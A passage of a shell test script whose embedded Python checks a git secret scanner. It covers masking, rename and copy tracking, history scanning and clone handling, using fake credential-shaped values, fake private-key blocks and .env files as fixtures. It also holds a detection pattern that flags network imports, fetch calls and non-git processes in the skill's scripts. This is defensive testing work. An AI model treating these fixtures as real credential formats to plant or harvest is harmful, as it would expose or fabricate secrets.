       'spring.datasource.pass' + 'word' + e + 'P@ssZZrd!', 'db.pass' + 'word: S3cr#ZZ99', 'PASS' + 'WORD' + e + 'test1234',
       'CACHE_KE' + 'Y_PREFIX' + e + 'app:v2', 'apiKe' + 'yHeader: ' + a + 'X-Api-Key' + a,
       '//registry.npmjs.org/:_authTo' + 'ken' + e + 'npm_ZZTOK123', 'url ' + e + ' https://u:ZZGITPW' + '@gitlab.com/x',
       '//registry.npmjs.org/:_au' + 'th' + e + 'ZZNPMAUTH64', 'cache ' + e + ' rediss://:ZZRPW' + '@host:6380',
       'const pass' + 'word ' + e + ' ' + q + chr(0x79d8) + chr(0x5bc6) + chr(0x9375) + q]
ok = ['DB_PASSWORD' + e + '<redacted: password>', chr(96) + 'DB_PASSWORD' + e + '<redacted: password>' + chr(96),
      'DB_PASSWORD' + e + '<redacted: password> npm start', 'postgres://u:<redacted: password>@host', 'TOKEN' + e + '<REDACTED>',
      'postgres://localhost/dev', 'type A ' + e + ' { token: string }', '<li key' + e + '{item.id} />', 'if (token ' + e + e + ' null) {}',
      'const passwordInput ' + e + ' el', 'primaryK' + 'ey: ' + a + 'id' + a, 'MAX_TOK' + 'ENS' + e + '4096',
      'const apiKey ' + e + ' process.env.API_KEY;', 'SECRET_KEY ' + e + ' os.environ[' + q + 'SECRET_KEY' + q + ']',
      'TOKEN_MODE' + e + 'strict', 'CACHE_KEY_ENABLED' + e + 'true', 'curl -H ' + q + 'Authorization: Bearer ' + d + 'TOKEN' + q,
      'postgres://u:' + d + '{DB_PASS}@db/x', 'token_limit: 10000000', 'PASSWORD' + e + 'none', 'token: Optional[str]',
      'apiKey: this.config.apiKey', 'https://registry.npmjs.org/@scope/pkg', 'https://host:8080/a@b', 'ssh://git@github.com/o/r',
      'fmt ' + e + ' ' + q + '%s://%s:%s@%s' + q, 'GIT_AUTHOR_NAME' + e + 'Jane', 'const pass' + 'word ' + e + ' ' + q + chr(233) + chr(233) + q]
tmp = []
def repo():
    t = tempfile.mkdtemp(); tmp.append(t)
    g = lambda *x: subprocess.run(['git', '-C', t] + list(x), check=True, capture_output=True)
    g('init', '-q'); g('config', 'user.email', 'p@x'); g('config', 'user.name', 'p')
    return t, g
def put(t, p, s):
    os.makedirs(os.path.dirname(os.path.join(t, p)), exist_ok=True); open(os.path.join(t, p), 'w').write(s)
scan = lambda mode, cwd, *x: subprocess.run(['sh', script, mode] + list(x), stdin=subprocess.DEVNULL, capture_output=True, text=True, cwd=cwd)
t, g = repo()
r = scan('commit', t)
assert r.returncode == 2, 'a git failure did not fail the scan: %s' % r.stderr
assert scan('bogus', t).returncode == 2 and scan('mask', t).returncode == 2, 'an unknown mode or a mask with no range passed'
g('commit', '-q', '--allow-empty', '-m', 'root'); os.makedirs(os.path.join(t, 'sub'))
put(t, 'f.txt', chr(10).join(hit + ok) + chr(10))
put(t, '.env', 'ZZENVVALUE' + chr(10))
templates = ['.env.example', '.env.sample', '.env.template', '.env.dist', '.env.local.example']
for p in templates:
    put(t, p, 'API_KE' + 'Y' + e + 'ZZLIVEKEY12345' + chr(10))
stores = ['.git-credentials', 'infra/terraform.tfstate', 'infra/terraform.tfstate.backup', '.aws/credentials', 'k/kubeconfig',
          '.pypirc', '.docker/config.json', '.kube/config', 'CONF/.ENV']
for p in ['similarity-svc/secrets.json', 'renamer/.env', 'id_ecdsa'] + stores:
    put(t, p, 'ZZENVVALUE' + chr(10))
put(t, 'keys/deploy', 'x' + chr(10)); put(t, 'dump.sql', chr(0) * 1100000)
colon = ['a:b.txt']
put(t, colon[0], hit[0] + chr(10))
put(t, 'keys/deploy.pub', 'ssh-ed25519 AAAA' + chr(10)); put(t, 'small.sql', 'insert;' + chr(10)); put(t, 'src/secrets.ts', 'export const load = 1;' + chr(10))
g('add', '-A', '-f'); g('config', 'diff.external', 'cat'); g('config', 'diff.noprefix', 'true'); g('config', 'log.showSignature', 'true')
named = ['.env', 'similarity-svc/secrets.json', 'renamer/.env', 'keys/deploy', 'id_ecdsa', 'dump.sql'] + stores
values = ['abcdef123', 'opaque123', 'ZZFAKE', 'ZZPW', 'hunter22x', 'c2lnbmF0', 'ZZENV', 'ZZLIVE', 'ZZ24', 'Hunter', 'ZZrd', 'ZZ99', 'ZZTOK', 'ZZGITPW',
          'ZZNPMAUTH', 'ZZRPW', chr(0x79d8) + chr(0x5bc6) + chr(0x9375)]
for mode in ('staged', 'tree', 'commit'):
    if mode == 'commit': g('config', '--unset', 'diff.external'); g('commit', '-qm', 'x')
    r = scan(mode, os.path.join(t, 'sub'))
    got = {int(l.split(':')[1]) for l in r.stdout.splitlines() if l.startswith('f.txt:')}
    assert r.returncode == 1 and got == set(range(1, len(hit) + 1)), '%s found lines %s: %s' % (mode, sorted(got), r.stderr)
    assert all(p + ': ' in r.stdout for p in named) and all(p + ':1:' in r.stdout for p in templates), mode + ': ' + r.stdout
    assert not any(p + ': ' in r.stdout for p in ('small.sql', 'keys/deploy.pub', 'src/secrets.ts')), mode + ': ' + r.stdout
    assert colon[0] + ':1: ' in r.stdout, mode + ': a path holding a colon was split at the wrong place: ' + r.stdout
    assert not any(v in r.stdout + r.stderr for v in values), mode + ': a value reached the output'
    if mode == 'tree': labels = {int(l.split(':')[1]): l.split(':', 2)[2].strip() for l in r.stdout.splitlines() if l.startswith('f.txt:')}
lib = 'plugins/atk/skills/security/scripts/lib/secret-shapes.mjs'
code = ('import {shapesOf} from ' + json.dumps(pathlib.Path(lib).resolve().as_uri()) + '; import {readFileSync} from ' + json.dumps('node:fs')
        + '; console.log(JSON.stringify(JSON.parse(readFileSync(0, ' + json.dumps('utf8') + ')).map(shapesOf)));')
js = json.loads(subprocess.run(['node', '--input-type' + e + 'module', '-e', code], input=json.dumps(hit + ok), capture_output=True, text=True).stdout)
diff = [(i + 1, labels.get(i + 1, ''), js[i]) for i in range(len(hit + ok)) if labels.get(i + 1, '') != js[i]]
assert not diff, 'secret-shapes.mjs labels differ from the tree mode (line, sh, module): %s' % diff
src = open(lib).read()
marked = lambda name: re.findall(r'\x27([^\x27]+)\x27', re.search('// ' + name + r': begin.*?\n(.*?)\n// ' + name + ': end', src, re.S).group(1))
F = re.search(r'\nF=.(.*?).\nT=', block, re.S).group(1).split(); T = re.search(r'\nT=.(.*?).\n', block).group(1).split()
assert marked('credential-files') == F and marked('credential-file-templates') == T, 'secret-shapes.mjs lists of files differ from F and T'
for rule in ('1048576', '-M20%', '-C100%', '--find-copies-harder', 'a file rule 9 names, not read', 'a file beside a .pub of the same name',
             'a .sql or .csv over a megabyte, ask whether it holds real data'):
    assert rule in block and rule in src, 'a rule for unread files is no longer in both secret-scan.sh and secret-shapes.mjs: ' + rule
m = scan('mask', t, 'HEAD~1..HEAD')
assert m.stdout.count('<redacted: a line holding') == len(hit) + len(templates) + len(colon) and not any(v in m.stdout for v in values), 'mask left a value'
g('rm', '-q', '--cached', '.env')
assert '.env: ' not in scan('staged', t).stdout, 'a staged deletion of a rule 9 file was reported'
t, g = repo()
put(t, 'settings.py', 'SECRET_KEY ' + e + ' ' + q + 'ZZHEADER1234' + q + chr(10) + ''.join('    line%d ' % i + e + ' 1' + chr(10) for i in range(12)))
put(t, 'fixture.js', '-----BEGIN RSA PRIV' + 'ATE KEY-----' + chr(10) + ('ZZKEYBODY' + 'A' * 55 + chr(10)) * 4 + '-----END RSA PRIVATE KEY-----' + chr(10) + 'const after ' + e + ' 1;' + chr(10))
put(t, 'tail.js', '-----BEGIN RSA PRIV' + 'ATE KEY-----' + chr(10) + ('ZZKEYBODY' + 'B' * 55 + chr(10)) * 4 + '-----END RSA PRIVATE KEY-----' + chr(10) + 'const after ' + e + ' 1;' + chr(10))
put(t, 'gone.txt', 'a' + chr(10) + hit[0] + chr(10)); put(t, '.env', 'MODE' + e + 'ZZPLAINVAL' + chr(10))
g('add', '-A'); g('commit', '-qm', 'a'); g('mv', '.env', 'env.bak')
put(t, 'settings.py', open(os.path.join(t, 'settings.py')).read().replace('line9 ' + e + ' 1', 'line9 ' + e + ' 2'))
put(t, 'fixture.js', 'const before ' + e + ' 0;' + chr(10) + open(os.path.join(t, 'fixture.js')).read())
put(t, 'tail.js', open(os.path.join(t, 'tail.js')).read() + 'const later ' + e + ' 2;' + chr(10))
os.remove(os.path.join(t, 'gone.txt')); g('commit', '-qam', 'b')
m = scan('mask', t, 'HEAD~1...HEAD')
assert m.returncode == 1 and 'ZZHEADER' not in m.stdout and 'ZZKEYBODY' not in m.stdout and 'const before' in m.stdout and 'const after' in m.stdout, 'mask left a value in a header or a key body'
assert 'gone.txt:2: ' in m.stderr and 'fixture.js:2: ' in m.stderr, 'masked.txt misnamed a line: ' + m.stderr
assert 'env.bak: renamed from .env' in m.stderr and 'ZZPLAIN' not in m.stdout, 'a renamed rule 9 file reached the masked diff'
r = scan('commit', t)
assert 'env.bak: renamed from .env' in r.stdout and 'ZZPLAIN' not in r.stdout + r.stderr, 'commit mode missed a renamed rule 9 file'
put(t, 'settings.py', 'x' + chr(10)); put(t, 'new.js', 'const tok' + 'en ' + e + ' ' + q + 'ZZUNTRACKED99' + q + ';' + chr(10) + 'const fine ' + e + ' 3;' + chr(10))
m = scan('mask', t, '--worktree')
assert '+x' in m.stdout and 'const fine' in m.stdout and 'ZZUNTRACKED' not in m.stdout and 'new.js:1: ' in m.stderr, 'the working-tree mask missed a change'
assert subprocess.run(['git', '-C', t, 'diff', '--cached', '--name-only'], capture_output=True, text=True).stdout == '', 'the working-tree mask touched the index'
t, g = repo()
put(t, '.env', 'MODE' + e + 'ZZMVPLAIN' + chr(10)); put(t, '.env.example', 'MODE' + e + 'x' + chr(10)); put(t, 'UP/.ENV', 'MODE' + e + 'ZZMVPLAIN' + chr(10))
put(t, 'config.js', 'const k ' + e + ' ' + q + 'sk_' + 'live_ZZREMOVED1' + q + ';' + chr(10)); g('add', '-A'); g('commit', '-qm', 'a')
os.rename(os.path.join(t, '.env'), os.path.join(t, 'env.bak'))
m = scan('mask', t, '--worktree')
assert 'env.bak: renamed from .env' in m.stderr and 'ZZMVPLAIN' not in m.stdout, 'a plain mv of a rule 9 file reached the working-tree mask'
os.rename(os.path.join(t, 'env.bak'), os.path.join(t, '.env'))
g('rm', '-q', '--cached', '.env'); put(t, 'config.js', 'const k ' + e + ' 1;' + chr(10)); g('add', 'config.js')
m = scan('mask', t, '--cached')
assert m.returncode == 1 and 'ZZMVPLAIN' not in m.stdout and 'ZZREMOVED' not in m.stdout and 'config.js:1: ' in m.stderr, 'the staged mask showed a deleted or removed value'
g('reset', '-q', '--hard'); g('mv', '.env', 'staged.bak'); g('mv', '.env.example', 'example.bak'); g('mv', 'UP/.ENV', 'up.bak')
r = scan('staged', t)
assert 'staged.bak: renamed from .env' in r.stdout and 'up.bak: renamed from UP/.ENV' in r.stdout and 'example.bak' not in r.stdout, 'staged mode missed a rename, or did not read a renamed template'
g('reset', '-q', '--hard'); shutil.copy(os.path.join(t, '.env'), os.path.join(t, 'copy.bak')); shutil.copy(os.path.join(t, '.env'), os.path.join(t, '.env.dist'))
g('add', 'copy.bak', '.env.dist'); r = scan('staged', t)
assert 'copy.bak: copied from .env' in r.stdout and '.env.dist: ' not in r.stdout, 'a copy of a rule 9 file was read, or a template made from one was not'
g('reset', '-q', '--hard'); g('mv', '.env', 'env ' + q + 'x' + q + '.bak'); g('commit', '-qm', 'b')
m = scan('mask', t, 'HEAD~1..HEAD')
assert 'renamed from .env' in m.stderr and 'ZZMVPLAIN' not in m.stdout, 'a rename to a path git quotes reached the masked diff'
put(t, 'd.csv', ''.join('row%d,ZZDUMPROW' % i + 'x' * 1000 + chr(10) for i in range(1100))); put(t, 'keys/deploy', 'ZZKEYFILE' + chr(10))
put(t, 'keys/deploy.pub', 'ssh-ed25519 AAAA' + chr(10)); put(t, 'keys/a' + q + 'b', 'ZZKEYFILE' + chr(10)); put(t, 'keys/a' + q + 'b.pub', 'ssh-ed25519 AAAA' + chr(10)); put(t, '.gitattributes', 'conf.yml -diff' + chr(10)); put(t, 'conf.yml', hit[0] + chr(10))
g('add', '-A'); g('commit', '-qm', 'c')
m = scan('mask', t, 'HEAD~1..HEAD')
assert 'ZZDUMPROW' not in m.stdout and 'ZZKEYFILE' not in m.stdout and 'd.csv: ' in m.stderr and 'keys/deploy: ' in m.stderr, 'a dump or a file beside a .pub reached the masked diff'
assert 'conf.yml: binary to git, not scanned' in m.stderr, 'a file git treats as binary was not named'
assert 'ZZDUMPROW' not in scan('tree', t).stdout, 'tree mode read a dump'
assert scan('mask', t, 'HEAD...').returncode == 2, 'a range with no head passed'
# --to writes what mask prints, under atk/ in the git directory alone, and leaves nothing after a failure.
m = scan('mask', t, 'HEAD~1..HEAD'); w = scan('mask', t, 'HEAD~1..HEAD', '--to', 'review/r1')
d = os.path.realpath(os.path.join(t, '.git', 'atk', 'review', 'r1'))
got = [open(os.path.join(d, f)).read() for f in ('diff.patch', 'masked.txt')]
assert w.returncode == m.returncode and got == [m.stdout, m.stderr] and m.stderr, 'mask --to wrote something other than what mask prints'
assert [os.path.realpath(l.rsplit(': ', 1)[0]) for l in w.stdout.splitlines()] == [os.path.join(d, f) for f in ('diff.patch', 'masked.txt')], 'mask --to did not print the two paths alone: ' + w.stdout
assert scan('mask', t, 'nosuchrev...HEAD', '--to', 'review/r1').returncode == 2 and os.listdir(d) == [], 'a failed mask --to left a file'
for bad in ('r1', '../x', 'a/..', 'a/../b', '/tmp/b', 'a/b/c', 'a/', 'a b/c', '.a/b', ''):
    assert scan('mask', t, 'HEAD~1..HEAD', '--to', bad).returncode == 2, 'mask --to took the name ' + repr(bad)
assert scan('mask', t, 'HEAD~1..HEAD', '--to').returncode == 2 and scan('mask', t, 'HEAD~1..HEAD', 'x').returncode == 2, 'mask took a stray argument'
assert os.listdir(os.path.join(t, '.git', 'atk')) == ['review'] and os.listdir(os.path.join(t, '.git', 'atk', 'review')) == ['r1'], 'a refused name left a directory'
# A range whose head is not checked out, as a pull request is read by its ref: a key whose .pub only that head has stays out.
g('branch', 'under-review'); g('checkout', '-q', '--detach', 'HEAD~1')
m = scan('mask', t, 'HEAD...under-review')
assert 'ZZKEYFILE' not in m.stdout and 'keys/deploy: a file beside a .pub' in m.stderr, 'a file beside a .pub reached the masked diff of a head that is not checked out'
# A key or a dump is known by either side of the diff, and by the name git quotes: each case is what the base
# holds, what replaces it, the path to be named, and whether the modes that print no removed line name it too.
# The ranges are read from an empty branch, so only the two ends can tell.
key = ''.join('ZZOLDKEY%d word' % i + chr(10) for i in range(12)); edited = key.replace('KEY5', 'KEY5b'); pub = 'ssh-ed25519 AAAA' + chr(10)
dump = ('ZZOLDDUMP' + ',' * 1000 + chr(10)) * 1100; cut = dump[:3000]
sides = {'a key deleted with its .pub': ({'dep': key, 'dep.pub': pub}, {}, 'dep', False),
         'a key deleted beside its .pub': ({'dep': key, 'dep.pub': pub}, {'dep.pub': pub}, 'dep', False),
         'a key edited, its .pub removed': ({'dep': key, 'dep.pub': pub}, {'dep': edited}, 'dep', True),
         'a key renamed and edited, its .pub left': ({'dep': key, 'dep.pub': pub}, {'other': edited, 'dep.pub': pub}, 'other: renamed from dep', True),
         'a key renamed to a name the pathspec leaves out': ({'dep': key, 'dep.pub': pub}, {'dep.pem': key}, 'dep.pem: renamed from dep', True),
         'a key renamed to such a name and to a third path': ({'dep': key, 'dep.pub': pub}, {'dep.pem': key, 'other': edited}, 'other: renamed or copied from dep', False),
         'a key copied': ({'dep': key, 'dep.pub': pub}, {'dep': key, 'dep.pub': pub, 'other': key}, 'other: copied from dep', True),
         'a dump deleted': ({'big.csv': dump}, {}, 'big.csv', False),
         'a dump cut short': ({'big.csv': dump}, {'big.csv': cut}, 'big.csv', False),
         'a dump renamed and edited': ({'big.csv': dump}, {'big.txt': dump + 'x' + chr(10)}, 'big.txt: renamed from big.csv', True),
         'a dump with a quoted path': ({}, {'d' + q + '%s.CSV': dump}, q + 'd' + chr(92) + q + '%s.CSV' + q, True),
         'a key with a quoted path, its .pub ignored': ({}, {'k' + q + 'y': key, 'k' + q + 'y.pub': pub, '.gitignore': '*.pub' + chr(10)}, q + 'k' + chr(92) + q + 'y' + q, True)}
for name, (before, after, path, always) in sides.items():
    t, g = repo()
    put(t, 'keep', 'x' + chr(10))
    for p in before: put(t, p, before[p])
    g('add', '-A'); g('commit', '-qm', 'a'); g('branch', 'base')
    for p in before: os.remove(os.path.join(t, p))
    for p in after: put(t, p, after[p])
    runs = [('--worktree', scan('mask', t, '--worktree'))]
    g('add', '-A'); runs += [('--cached', scan('mask', t, '--cached')), ('staged', scan('staged', t))]
    g('checkout', '-qb', 'head'); g('commit', '-qm', 'b'); runs += [('commit', scan('commit', t))]
    g('checkout', '-q', '--orphan', 'none'); g('rm', '-qrf', '.'); runs += [(r, scan('mask', t, r)) for r in ('base...head', 'base..head')]
    for mode, m in runs:
        plain = mode in ('staged', 'commit')
        named = any(l.startswith((path + ':', path + ',')) for l in (m.stdout if plain else m.stderr).splitlines())
        assert 'ZZOLD' not in m.stdout + m.stderr, '%s: %s reached the masked diff' % (mode, name)
        assert named == (always or not plain), '%s: %s was %snamed: %s' % (mode, name, '' if named else 'not ', m.stderr + m.stdout)
t, g = repo()
put(t, 'd' + q + 'x.csv', 'DB_PA' + 'SS' + e + 'ZZTREEROW' + chr(10) + dump); put(t, 'o' + q + 'x', hit[0] + chr(10)); g('add', '-A')
r = scan('tree', t).stdout
assert q + 'd' + chr(92) + q + 'x.csv' + q + ': a .sql or .csv over a megabyte' in r and 'd' + q + 'x.csv:1: ' not in r and 'o' + q + 'x:1: ' in r, 'tree mode missed a dump with a quoted path, or read it: ' + r
# The commands that read a pull request and post its review are plain ones: a headless session that allows only
# specific commands refuses a variable, a substitution, a subshell, a chain and a redirection.
fence, pulls = False, []
for l in open('plugins/atk/shared/ticket-adapters.md').read().splitlines():
    if l.startswith(chr(96) * 3): fence = l.endswith('bash')
    elif fence and re.match('(git|gh|sh|node|[(]|[a-z]+=)', l): pulls.append(re.sub('<[a-z][^<>]*>', 'X', l.split('  #')[0]))
assert any('worktree add' in l for l in pulls) and any('post-review.mjs' in l for l in pulls), 'the pull request commands were not found'
for l in pulls: assert not re.search('[' + chr(36) + '();|&>]|^[a-z]+=', l), 'not a plain command in ticket-adapters.md: ' + l
t, g = repo()
put(t, 'a.txt', 'x' + chr(10))
m = scan('mask', t, '--worktree')
assert m.returncode == 0 and '+x' in m.stdout, 'the working-tree mask failed in a repository with no commit: ' + m.stderr
for t in tmp: shutil.rmtree(t)
print('OK secret scan, %d shapes found, %d clean lines passed, four modes, secret-shapes.mjs agrees' % (len(hit), len(ok)))"

# atk:security's history scan on a history built here, since every value it must find is one no
# committed file may hold: a secret committed then deleted is removed, one still there is present,
# a template's secret is read; a credential file ever committed, one renamed and one copied to a name
# the list does not hold, a key beside a .pub, and a dump over a megabyte at each path it was ever at
# are named and never read; a private key is one hit, a key replaced in place is a second one, and a
# certificate hides nothing after it; a path git quotes is unquoted; a secret a merge only carries is
# reported once, at its own commit, and one added in a conflict resolution once, at the merge; a
# git replace object changes nothing. The same hits come back with the user's diff, merge, root,
# hunk, quoting, colour and textconv settings, no value and no remote URL reaches either stream, a
# shallow clone exits 3 and a partial clone exits 3 without walking, and a bad argument or a
# directory outside any repository exits 2 with nothing on standard output. No script of the skill
# imports a network module or calls fetch, and every process it starts is git
python3 -c "
import glob, json, os, re, shutil, stat, subprocess, sys, tempfile
for f in glob.glob('plugins/atk/skills/security/scripts/**/*.mjs', recursive=True):
    src = open(f).read()
    bad = re.findall(r'(?:from|import)[ (]*[\x27\x22](?:node:)?(?:http|https|http2|net|tls|dgram|dns)[\x27\x22]|[^a-zA-Z_.]fetch *[(]|require *[(]', src)
    bad += [c for c in re.findall(r'(?<![.\w])(?:spawn|execFileSync|execSync|exec|execFile|fork)[(][^,)]*', src) if not c.endswith(chr(39) + 'git' + chr(39))]
    assert not bad, '%s reaches the network or starts something other than git: %s' % (f, bad)
script = os.path.abspath('plugins/atk/skills/security/scripts/history-scan.mjs')
q, e, a = chr(34), chr(61), chr(39)
aws = 'AK' + 'IA' + 'ZZHISTGONE00000A'; gh = 'ghp' + '_ZZHISTKEEP12345'; pw = 'ZZMERGE' + 'PW77'; envv = 'ZZHISTENV' + 'VAL1'
bodya = 'ZZBODYA' + 'A' * 57; bodyb = 'ZZBODYB' + 'B' * 57; dumpv = 'ZZDUMP' + 'HIST99'; pubv = 'ZZPUB' + 'FILE88'
qv = 'sk_' + 'live_ZZQUOTED1'; tmplv = 'ZZTEMPLATE' + 'VAL2'; sidev = 'ghp' + '_ZZSIDEKEEP1234'; certpw = 'ZZCERT' + 'PW55'
notepw = 'ZZNOTE' + 'PW66'; first = 'ZZFIRST' + 'F' * 57; bodyc = 'ZZBODYC' + 'C' * 57; bodyd = 'ZZBODYD' + 'D' * 57
values = [aws, gh, pw, envv, bodya, bodyb, dumpv, pubv, qv, tmplv, sidev, certpw, notepw, first, bodyc, bodyd]
t = tempfile.mkdtemp(); r = os.path.join(t, 'repo'); os.makedirs(r)
def g(*x, check=True):
    return subprocess.run(['git', '-C', r] + list(x), check=check, capture_output=True, text=True, encoding='utf-8').stdout
def put(p, s):
    os.makedirs(os.path.dirname(os.path.join(r, p)), exist_ok=True); open(os.path.join(r, p), 'w', encoding='utf-8').write(s)
def scan(cwd, *args):
    p = subprocess.run(['node', script] + list(args), capture_output=True, text=True, encoding='utf-8', cwd=cwd)
    return p, (json.loads(p.stdout) if p.stdout else None)
def writable(fn, path, _):
    os.chmod(path, stat.S_IWRITE); fn(path)
pem = lambda body, head=None: '-----BEGIN RSA PRIV' + 'ATE KEY-----' + chr(10) + ((head or body) + chr(10)) + (body + chr(10)) * 3 + '-----END RSA PRIVATE KEY-----' + chr(10) + 'const after ' + e + ' 1;' + chr(10)
try:
    g('init', '-q'); g('config', 'user.email', 'p@x'); g('config', 'user.name', 'p'); g('config', 'commit.gpgsign', 'false')
    put('a.js', 'const k ' + e + ' ' + a + aws + a + ';' + chr(10)); put('b.js', 'x ' + e + ' 1' + chr(10)); g('add', '-A'); g('commit', '-qm', '1')
    put('a.js', 'x ' + e + ' 2' + chr(10)); g('commit', '-qam', '2'); c2 = g('rev-parse', 'HEAD').strip()
    put('b.js', 'x ' + e + ' 1' + chr(10) + 't ' + e + ' ' + a + gh + a + chr(10)); g('commit', '-qam', '3'); c3 = g('rev-parse', 'HEAD').strip()
    put('.env', 'API_TOKEN' + e + envv + chr(10)); put('.env.example', 'API_TOKEN' + e + tmplv + chr(10)); g('add', '-A'); g('commit', '-qm', '4')
    shutil.copy(os.path.join(r, '.env'), os.path.join(r, 'envcopy.txt')); g('add', 'envcopy.txt'); g('commit', '-qm', '4b')
    g('mv', '.env', 'env.bak'); g('commit', '-qm', '5'); g('rm', '-q', 'env.bak'); g('commit', '-qm', '6')
    put('keys/deploy', 'API_TOKEN' + e + pubv + chr(10)); put('keys/deploy.pub', 'ssh-ed25519 AAAA' + chr(10))
    put('data/d.sql', 'PASSWORD' + e + dumpv + chr(10) + ('-- filler ' + 'x' * 100 + chr(10)) * 11000); put('pem.js', pem(bodya))
    put('ca.js', '-----BEGIN CERTIFICATE-----' + chr(10) + ('MIIB' + 'C' * 60 + chr(10)) * 3 + '-----END CERTIFICATE-----' + chr(10) + 'DB_PA' + 'SS' + e + certpw + chr(10))
    put('notes.md', 'A key starts with -----BEGIN RSA PRIV' + 'ATE KEY----- in a PEM file.' + chr(10) + 'more' + chr(10) + 'DB_PA' + 'SS' + e + notepw + chr(10))
    put('ed.js', pem(bodyc, first))
    g('add', '-A'); g('commit', '-qm', '7'); c7 = g('rev-parse', 'HEAD').strip()
    put('pem.js', pem(bodyb)); put('ed.js', pem(bodyd, first)); g('mv', 'data', 'data2'); g('add', '-A'); g('commit', '-qm', '8'); c8 = g('rev-parse', 'HEAD').strip()
    g('checkout', '-qb', 'side'); put('c.js', 'y ' + e + ' 1' + chr(10)); put('s.js', 's ' + e + ' ' + a + sidev + a + chr(10)); g('add', '-A'); g('commit', '-qm', 's1')
    s1 = g('rev-parse', 'HEAD').strip()
    g('checkout', '-q', '-'); put('c.js', 'y ' + e + ' 2' + chr(10)); g('add', 'c.js'); g('commit', '-qm', 'm1')
    g('merge', '-q', 'side', check=False); put('c.js', 'DB_PA' + 'SS' + e + pw + chr(10)); g('add', 'c.js'); g('commit', '-qm', 'merge')
    merge = g('rev-parse', 'HEAD').strip()
    # a name git quotes, holding a quote, put straight into the index, since Windows cannot make the file
    odd = 'odd dir/n' + chr(228) + q + 'me.js'
    blob = subprocess.run(['git', '-C', r, 'hash-object', '-w', '--stdin'], input='const k ' + e + ' ' + a + qv + a + ';' + chr(10), capture_output=True, text=True, check=True).stdout.strip()
    g('-c', 'core.protectNTFS' + e + 'false', 'update-index', '--add', '--cacheinfo', '100644,' + blob + ',' + odd); g('commit', '-qm', 'odd')
    g('replace', c3, c2)
    p, out = scan(r)
    assert p.returncode == 0 and out['complete'], 'the scan did not finish: %s %s' % (p.returncode, p.stderr)
    got = sorted((h['kind'], h['path'], h['at_head']) for h in out['hits'])
    want = sorted([('secret', 'a.js', 'removed'), ('secret', 'b.js', 'present'), ('credential-file', '.env', 'path-gone'), ('secret', '.env.example', 'present'),
                   ('credential-file', 'envcopy.txt', 'present'), ('credential-file', 'env.bak', 'path-gone'), ('credential-file', 'keys/deploy', 'present'),
                   ('credential-file', 'data/d.sql', 'path-gone'), ('credential-file', 'data2/d.sql', 'present'), ('secret', 'pem.js', 'removed'),
                   ('secret', 'pem.js', 'present'), ('secret', 'ca.js', 'present'), ('secret', 'ed.js', 'removed'), ('secret', 'ed.js', 'present'),
                   ('secret', 'notes.md', 'present'), ('secret', 'notes.md', 'present'), ('secret', 's.js', 'present'), ('secret', 'c.js', 'present'), ('secret', odd, 'present')])
    assert got == want, 'hits %s, expected %s' % (sorted(out['hits'], key=str), want)
    by = {(h['path'], h['at_head']): h for h in out['hits']}
    assert by[('a.js', 'removed')]['shape'] == 'AWS access key' and by[('a.js', 'removed')]['line'] == 1, 'a shape or a line was wrong'
    assert by[('b.js', 'present')]['commit'] == c3 and by[('b.js', 'present')]['line'] == 2, 'a git replace object moved a hit to another commit'
    assert [by[('pem.js', s)]['commit'] for s in ('removed', 'present')] == [c7, c8] and by[('pem.js', 'removed')]['line'] == 1, 'a key replaced in place was not a second hit'
    assert [by[('ed.js', s)]['commit'] for s in ('removed', 'present')] == [c7, c8], 'a key whose first body line stayed was not a second hit when replaced'
    notes = sorted((h['line'], h['shape']) for h in out['hits'] if h['path'] == 'notes.md')
    assert [n[0] for n in notes] == [1, 3] and 'private key' not in notes[1][1], 'a line naming the marker hid the line after it: %s' % notes
    assert by[('ca.js', 'present')]['line'] == 6 and 'private key' not in by[('ca.js', 'present')]['shape'], 'a certificate was read as a key, or hid the line after it'
    assert by[('env.bak', 'path-gone')]['from'] == '.env' and by[('envcopy.txt', 'present')]['from'] == '.env', 'a rename or a copy lost its origin'
    assert by[('s.js', 'present')]['commit'] == s1 and by[('c.js', 'present')]['commit'] == merge, 'a merge reported a carried line, or missed its resolution'
    total = int(g('--no-replace-objects', 'rev-list', '--all', '--count'))
    assert 'refs/heads/side' in out['scanned']['refs'] and out['scanned']['commits'] == total, 'refs or commits miscounted: %s' % out['scanned']
    assert not any(v in p.stdout + p.stderr for v in values), 'a value reached the output'
    with open(os.path.join(r, '.git', 'info', 'attributes'), 'w') as f: f.write('*.js diff' + e + 'hide' + chr(10) + '*.sql diff' + e + 'hide' + chr(10))
    for k, v in (('diff.noprefix', 'true'), ('core.quotePath', 'true'), ('color.ui', 'always'), ('log.showSignature', 'true'), ('diff.hide.textconv', 'true'),
                 ('diff.renames', 'false'), ('log.diffMerges', 'combined'), ('log.showRoot', 'false'), ('diff.interHunkContext', '5')):
        g('config', k, v)
    p2, out2 = scan(os.path.join(r, 'keys'))
    assert p2.returncode == 0 and out2['hits'] == out['hits'], 'the user settings changed the hits: %s' % out2['hits']
    sh = os.path.join(t, 'shallow')
    subprocess.run(['git', 'clone', '-q', '--no-checkout', '--depth', '1', 'file://' + r, sh], check=True, capture_output=True)
    subprocess.run(['git', '-C', sh, 'fetch', '-q', '--depth', '1'], check=True, capture_output=True)
    p, out = scan(sh)
    assert p.returncode == 3 and not out['complete'] and out['incomplete_reason'] == 'shallow clone', 'a shallow clone did not exit 3: %s' % p.returncode
    assert len(out['remotes']) == 1 and sorted(out['remotes'][0]) == ['last_fetched', 'name'] and out['remotes'][0]['name'] == 'origin' and out['remotes'][0]['last_fetched'], 'remotes: %s' % out['remotes']
    assert not any(x in p.stdout for x in (r, json.dumps(r)[1:-1])) and not any(v in p.stdout + p.stderr for v in values), 'a remote URL or a value reached the output'
    g('config', 'uploadpack.allowFilter', 'true'); pc = os.path.join(t, 'partial')
    subprocess.run(['git', 'clone', '-q', '--no-checkout', '--filter' + e + 'blob:none', 'file://' + r, pc], check=True, capture_output=True)
    p, out = scan(pc)
    assert p.returncode == 3 and out['incomplete_reason'].startswith('partial clone') and not out['hits'], 'a partial clone was walked: %s' % p.returncode
    outside = os.path.join(t, 'outside'); os.makedirs(outside)
    for cwd, args in ((r, ['--max-seconds']), (r, ['--max-seconds', '0']), (r, ['--max-seconds', '2147484']), (r, ['--bogus']), (outside, [])):
        p, _ = scan(cwd, *args)
        assert p.returncode == 2 and not p.stdout and p.stderr.startswith('history-scan: '), 'not refused with exit 2: %s %s' % (args, p.stderr)
finally:
    shutil.rmtree(t, **({'onexc': writable} if sys.version_info >= (3, 12) else {'onerror': writable}))
print('OK security history scan, %d hits, settings change nothing, shallow and partial clones exit 3' % len(want))"

# atk:security's history scan on a bundle that names the private key marker in its code, about
